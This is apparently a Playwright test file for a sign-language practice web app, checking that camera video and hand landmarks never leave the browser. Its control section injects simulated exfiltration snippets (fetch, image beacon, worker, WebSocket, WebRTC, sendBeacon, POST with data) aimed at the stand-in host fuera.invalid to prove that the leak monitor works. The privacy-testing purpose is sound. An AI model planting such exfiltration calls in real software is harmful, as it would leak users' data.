import type { Page } from "@playwright/test";
import { conVista, expect, PALABRA, test } from "./avatars";
import { type Fuga, vigilar } from "./net";

/**
 * Privacidad (H11): la práctica no envía video, frames ni landmarks. Se recorre la app con la cámara falsa (PopSign "book",
 * CC BY 4.0: una persona con las manos a la vista) y con el registro local de landmarks activado, que es el caso en que más
 * datos hay a mano. Cualquier salida es un fallo. `/capture` queda fuera: es la única excepción y pide clave y consentimiento.
 */
const abrir = async (page: Page, base: string) => {
  await conVista(page, "woman", { logAttempts: true, logLandmarks: true });
  return vigilar(page.context(), page, base);
};
/** intentos guardados en este navegador que tienen landmarks: prueba de que había algo que filtrar */
const conLandmarks = (page: Page) => page.evaluate(() => new Promise<number>((res, rej) => {
  const o = indexedDB.open("signseal-log", 1);
  o.onupgradeneeded = () => o.transaction!.abort();        // la app aún no la creó: no crearla vacía
  o.onerror = () => res(0);
  o.onsuccess = () => { const r = o.result.transaction("landmarks").objectStore("landmarks").count(); r.onsuccess = () => { o.result.close(); res(r.result); }; r.onerror = () => rej(r.error); };
}));
const descargar = async (page: Page, id: string, listo: string) => {
  const dl = page.getByTestId(id);
  await expect(dl.or(page.getByTestId(listo)).first()).toBeVisible({ timeout: 30_000 });
  if (await dl.isVisible()) await dl.getByRole("button", { name: "Download" }).click();
};

test("letras, velocidad y deletreo: nada sale del navegador", async ({ page, baseURL }) => {
  const red = await abrir(page, baseURL!);
  await page.goto("/practice/letters?letter=B");
  await page.getByTestId("start").click({ timeout: 120_000 });          // M06: las letras siguen solas, sin otra pantalla de resultado
  await expect.poll(() => conLandmarks(page), { message: "el intento guardó landmarks" }).toBeGreaterThan(0);
  for (const r of ["/practice/speed", "/practice/spell"]) {
    await page.goto(r);
    await page.getByTestId("start").click({ timeout: 120_000 });
    await page.waitForTimeout(3000);                           // la cámara y el modelo trabajando
  }
  expect(red.vistas.some((v) => v.endsWith("m1_letras_v4.onnx")), "el modelo se cargó con la vigilancia puesta").toBe(true);
  expect(red.fugas).toEqual([]);
});

test("palabras: nada sale del navegador", async ({ page, baseURL }) => {
  const red = await abrir(page, baseURL!);
  await page.goto("/practice/words?sign=ASLLEX:A_01_027");
  await descargar(page, "words-download", "start");
  await page.getByTestId("start").click({ timeout: 180_000 });
  await expect(page.getByTestId("feedback")).toBeVisible();
  await expect.poll(() => conLandmarks(page), { message: "el intento guardó landmarks" }).toBeGreaterThan(0);
  expect(red.vistas.some((v) => v.includes("m2_palabras_v4"))).toBe(true);
  expect(red.fugas).toEqual([]);
});

test("turnos: nada sale del navegador", async ({ page, baseURL }) => {
  const red = await abrir(page, baseURL!);
  await page.goto("/labs/turns");
  await descargar(page, "turns-download", "turn-toggle");
  const btn = page.getByTestId("turn-toggle");
  await expect(btn).toBeEnabled({ timeout: 180_000 });
  await btn.click();
  await page.waitForTimeout(3000);
  await btn.click();
  await expect(page.getByTestId("turn-result")).toBeVisible();
  expect(red.vistas.some((v) => v.includes("unico_v4"))).toBe(true);
  expect(red.fugas).toEqual([]);
});

test("Look up, Words y Spelling: el texto buscado y el avatar no salen del navegador", async ({ page, baseURL }) => {
  const red = await abrir(page, baseURL!);
  const player = page.getByTestId("sign-player");
  await page.goto("/look-up");
  await page.getByTestId("lookup-input").fill("Hello my friend Zoraida");
  await page.getByTestId("lookup-go").click();
  await expect(page.getByTestId("chips")).toContainText("Z-O-R-A-I-D-A");
  await expect(player).toHaveAttribute("data-avatar", "ready");
  expect(red.vistas.filter((v) => /zoraida/i.test(v)), "el texto no viaja en ninguna URL").toEqual([]);
  for (const r of [PALABRA, "/spelling", "/spelling/words"]) {
    await page.goto(r);
    await expect(player).toHaveAttribute("data-avatar", "ready");
  }
  expect(red.vistas.some((v) => v.endsWith(".glb"))).toBe(true);
  expect(red.fugas).toEqual([]);
});

/** Control: la vigilancia detecta cada vía de salida. Sin esto, una lista vacía no demostraría nada. */
const FUERA = "https://fuera.invalid";                          // .invalid nunca resuelve: no se contacta con nadie
const CONTROLES: { nombre: string; js: string; espera: Fuga["tipo"] }[] = [
  { nombre: "fetch a otro origen", js: `fetch("${FUERA}/x").catch(() => {})`, espera: "bloqueado" },
  { nombre: "imagen de otro origen", js: `void (new Image().src = "${FUERA}/p.gif?d=1")`, espera: "bloqueado" },
  { nombre: "fetch a otro origen desde un worker", js: `void new Worker(URL.createObjectURL(new Blob(['fetch("${FUERA}/w").catch(() => {})'])))`, espera: "bloqueado" },
  { nombre: "WebSocket", js: `try { void new WebSocket("wss://fuera.invalid/s"); } catch {}`, espera: "canal" },
  { nombre: "WebRTC", js: `void new RTCPeerConnection()`, espera: "canal" },
  { nombre: "sendBeacon al propio servidor", js: `void navigator.sendBeacon("/api/v1/health", "landmarks")`, espera: "envio" },
  { nombre: "POST con cuerpo al propio servidor", js: `fetch("/api/v1/health", { method: "POST", body: "landmarks" }).catch(() => {})`, espera: "envio" },
  { nombre: "POST desde un worker al propio servidor", js: `void new Worker(URL.createObjectURL(new Blob(['fetch("' + location.origin + '/api/v1/health", { method: "POST", body: "landmarks" }).catch(() => {})'])))`, espera: "envio" },
  { nombre: "datos en la URL de la API", js: `fetch("/api/v1/health?d=landmarks").catch(() => {})`, espera: "envio" },
];
test("control: la vigilancia detecta cada vía de salida", async ({ page, baseURL }) => {
  const red = await abrir(page, baseURL!);
  await page.goto("/");
  await expect(page.locator("h1").first()).toBeVisible();
  expect(red.fugas, "la página de inicio, sin inyectar nada").toEqual([]);
  for (const c of CONTROLES) {
    red.fugas.length = 0;
    await page.evaluate(`(() => { ${c.js}; })()`);           // sin esperar: varias nunca responden
    await expect.poll(() => red.fugas.map((f) => f.tipo), { message: c.nombre, timeout: 10_000 }).toContain(c.espera);
  }
});
test("control: sin la política de contenido, una petición externa también se detecta", async ({ page, baseURL }) => {
  await page.route((u) => u.pathname === "/", async (r) => { const res = await r.fetch(); const h = res.headers(); delete h["content-security-policy"]; await r.fulfill({ response: res, headers: h }); });
  await page.route(`${FUERA}/**`, (r) => r.abort());
  const red = await abrir(page, baseURL!);
  await page.goto("/");
  await page.evaluate((u) => { void fetch(`${u}/x`, { mode: "no-cors" }).catch(() => {}); }, FUERA);
  await expect.poll(() => red.fugas.map((f) => f.tipo)).toContain("origen");
});

test("la política de contenido llega con la página, los workers y los modelos", async ({ request }) => {
  for (const u of ["/", "/practice/letters", "/artifacts/index.json", "/avatars/index.json"]) {
    const p = (await request.get(u)).headers()["content-security-policy"] ?? "";
    expect(p, u).toMatch(/(^|; )connect-src 'self' blob:(;|$)/);
    expect(p, u).toContain("default-src 'self'");
    expect(p.replace(/'unsafe-inline'/g, ""), u).not.toMatch(/https?:|wss?:|\*/);
  }
});
